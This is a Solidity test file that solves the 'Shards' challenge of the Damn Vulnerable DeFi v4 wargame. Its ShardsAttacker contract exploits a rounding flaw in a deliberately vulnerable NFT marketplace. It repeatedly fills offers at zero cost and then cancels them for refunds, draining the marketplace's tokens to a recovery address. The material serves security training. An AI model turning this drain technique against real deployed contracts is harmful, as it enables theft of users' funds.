// SPDX-License-Identifier: MIT
// Damn Vulnerable DeFi v4 (https://damnvulnerabledefi.xyz)
pragma solidity =0.8.25;

import {Test, console2} from "forge-std/Test.sol";
import {
    ShardsNFTMarketplace,
    IShardsNFTMarketplace,
    ShardsFeeVault,
    DamnValuableToken,
    DamnValuableNFT
} from "../../src/shards/ShardsNFTMarketplace.sol";
import {DamnValuableStaking} from "../../src/DamnValuableStaking.sol";
import {FixedPointMathLib} from "solmate/utils/FixedPointMathLib.sol";

contract ShardsChallenge is Test {
    address deployer = makeAddr("deployer");
    address player = makeAddr("player");
    address seller = makeAddr("seller");
    address oracle = makeAddr("oracle");
    address recovery = makeAddr("recovery");

    uint256 constant STAKING_REWARDS = 100_000e18;
    uint256 constant NFT_SUPPLY = 50;
    uint256 constant SELLER_NFT_BALANCE = 1;
    uint256 constant SELLER_DVT_BALANCE = 75e19;
    uint256 constant STAKING_RATE = 1e18;
    uint256 constant MARKETPLACE_INITIAL_RATE = 75e15;
    uint112 constant NFT_OFFER_PRICE = 1_000_000e6;
    uint112 constant NFT_OFFER_SHARDS = 10_000_000e18;

    DamnValuableToken token;
    DamnValuableNFT nft;
    ShardsFeeVault feeVault;
    ShardsNFTMarketplace marketplace;
    DamnValuableStaking staking;

    uint256 initialTokensInMarketplace;

    modifier checkSolvedByPlayer() {
        vm.startPrank(player, player);
        _;
        vm.stopPrank();
        _isSolved();
    }

    /**
     * SETS UP CHALLENGE - DO NOT TOUCH
     */
    function setUp() public {
        startHoax(deployer);

        // Deploy NFT contract and mint initial supply
        nft = new DamnValuableNFT();
        for (uint256 i = 0; i < NFT_SUPPLY; i++) {
            if (i < SELLER_NFT_BALANCE) {
                nft.safeMint(seller);
            } else {
                nft.safeMint(deployer);
            }
        }

        // Deploy token (used for payments and fees)
        token = new DamnValuableToken();

        // Deploy NFT marketplace and get the associated fee vault
        marketplace =
            new ShardsNFTMarketplace(nft, token, address(new ShardsFeeVault()), oracle, MARKETPLACE_INITIAL_RATE);
        feeVault = marketplace.feeVault();

        // Deploy DVT staking contract and enable staking of fees in marketplace
        staking = new DamnValuableStaking(token, STAKING_RATE);
        token.transfer(address(staking), STAKING_REWARDS);
        marketplace.feeVault().enableStaking(staking);

        // Fund seller with DVT (to cover fees)
        token.transfer(seller, SELLER_DVT_BALANCE);

        // Seller opens offers in the marketplace
        vm.startPrank(seller);
        token.approve(address(marketplace), SELLER_DVT_BALANCE); // for fees
        nft.setApprovalForAll(address(marketplace), true);
        for (uint256 id = 0; id < SELLER_NFT_BALANCE; id++) {
            marketplace.openOffer({nftId: id, totalShards: NFT_OFFER_SHARDS, price: NFT_OFFER_PRICE});
        }

        initialTokensInMarketplace = token.balanceOf(address(marketplace));

        vm.stopPrank();
    }

    /**
     * VALIDATES INITIAL CONDITIONS - DO NOT TOUCH
     */
    function test_assertInitialState() public view {
        assertEq(feeVault.owner(), deployer);
        assertEq(address(feeVault.token()), address(token));
        assertEq(address(feeVault.staking()), address(staking));

        assertEq(nft.balanceOf(deployer), NFT_SUPPLY - SELLER_NFT_BALANCE);
        assertEq(nft.balanceOf(address(marketplace)), marketplace.offerCount());
        assertEq(marketplace.offerCount(), SELLER_NFT_BALANCE);
        assertEq(marketplace.rate(), MARKETPLACE_INITIAL_RATE);
        assertGt(marketplace.feesInBalance(), 0);
        assertEq(token.balanceOf(address(marketplace)), marketplace.feesInBalance());

        assertEq(staking.rate(), STAKING_RATE);
        assertEq(staking.balanceOf(address(feeVault)), 0);
        assertEq(token.balanceOf(address(staking)), STAKING_REWARDS);
        assertEq(token.balanceOf(address(feeVault)), 0);
        assertEq(token.balanceOf(player), 0);
    }

    /**
     * CODE YOUR SOLUTION HERE
     */
    function test_shards() public checkSolvedByPlayer {
        
        ShardsAttacker attacker = new ShardsAttacker(token, nft,feeVault,marketplace, staking, recovery);
        attacker.attack();
    }

    /**
     * CHECKS SUCCESS CONDITIONS - DO NOT TOUCH
     */
    function _isSolved() private view {
        // Balance of staking contract didn't change
        assertEq(token.balanceOf(address(staking)), STAKING_REWARDS, "Not enough tokens in staking rewards");

        // Marketplace has less tokens
        uint256 missingTokens = initialTokensInMarketplace - token.balanceOf(address(marketplace));
        assertGt(missingTokens, initialTokensInMarketplace * 1e16 / 100e18, "Marketplace still has tokens");

        // All recovered funds sent to recovery account
        assertEq(token.balanceOf(recovery), missingTokens, "Not enough tokens in recovery account");
        assertEq(token.balanceOf(player), 0, "Player still has tokens");

        // Player must have executed a single transaction
        assertEq(vm.getNonce(player), 1);
    }
}



contract ShardsAttacker {

    uint256 constant STAKING_REWARDS = 100_000e18;
    uint256 constant NFT_SUPPLY = 50;
    uint256 constant SELLER_NFT_BALANCE = 1;
    uint256 constant SELLER_DVT_BALANCE = 75e19;
    uint256 constant STAKING_RATE = 1e18;
    uint256 constant MARKETPLACE_INITIAL_RATE = 75e15;
    uint112 constant NFT_OFFER_PRICE = 1_000_000e6;
    uint112 constant NFT_OFFER_SHARDS = 10_000_000e18;

    DamnValuableToken token;
    DamnValuableNFT nft;
    ShardsFeeVault feeVault;
    ShardsNFTMarketplace marketplace;
    DamnValuableStaking staking;
    address recovery;

    constructor(
        DamnValuableToken _token,
        DamnValuableNFT _nft,
        ShardsFeeVault _feeVault,
        ShardsNFTMarketplace _marketplace,
        DamnValuableStaking _staking,
        address _recovery
    ) {
        token = _token;
        nft = _nft;
        feeVault = _feeVault;
        marketplace = _marketplace;
        staking = _staking;
        recovery = _recovery;
    }

    function attack() external {
        // fee = 75e19 = SELLER_DVT_BALANCE 
        token.approve(address(marketplace), SELLER_DVT_BALANCE);
        // calculate the want for fill function which payment is zero
        //want * (price * rate / 1e6) / totalShards < 1
        uint256 nftPriceDvt = FixedPointMathLib.mulDivDown(uint256(NFT_OFFER_PRICE),MARKETPLACE_INITIAL_RATE, 1e6);
        uint256 wantmin= NFT_OFFER_SHARDS  / nftPriceDvt;
     
        uint64 offerId = 1;     


        // attack: if the marktPlacebalance > 0, fill and cancel the offer
        while(token.balanceOf(address(marketplace)) > SELLER_DVT_BALANCE * 1e16 / 100e18) {
            // current balance of the attack contract 
            // at beginning it is 0
            uint256 want;
            uint256 currentBalance = token.balanceOf(address(this));
            // the amount which can get when call cancel maximal is balanceOf marktPlace
            uint256 cancelMaxWant = token.balanceOf(address(marketplace)) * 1e6/ MARKETPLACE_INITIAL_RATE;
            uint256 balanceWant = currentBalance * NFT_OFFER_SHARDS / nftPriceDvt;
            // if balance is 0, 
            if (currentBalance ==0) {
                want = wantmin;
            }else {
                
               want = (balanceWant > cancelMaxWant) ? cancelMaxWant : balanceWant;
               
            }
       
            uint256 purchaseIndex =marketplace.fill(offerId, want);
            marketplace.cancel(offerId,purchaseIndex);

            if (token.balanceOf(address(marketplace)) < 1e18) {
                break;
        }
        console2.log("token balance in marketplace:", token.balanceOf(address(marketplace)));
        console2.log("token balance in attack contract:", token.balanceOf(address(this)));
                       
        }
    
        token.transfer(recovery, token.balanceOf(address(this)));
       
    }
}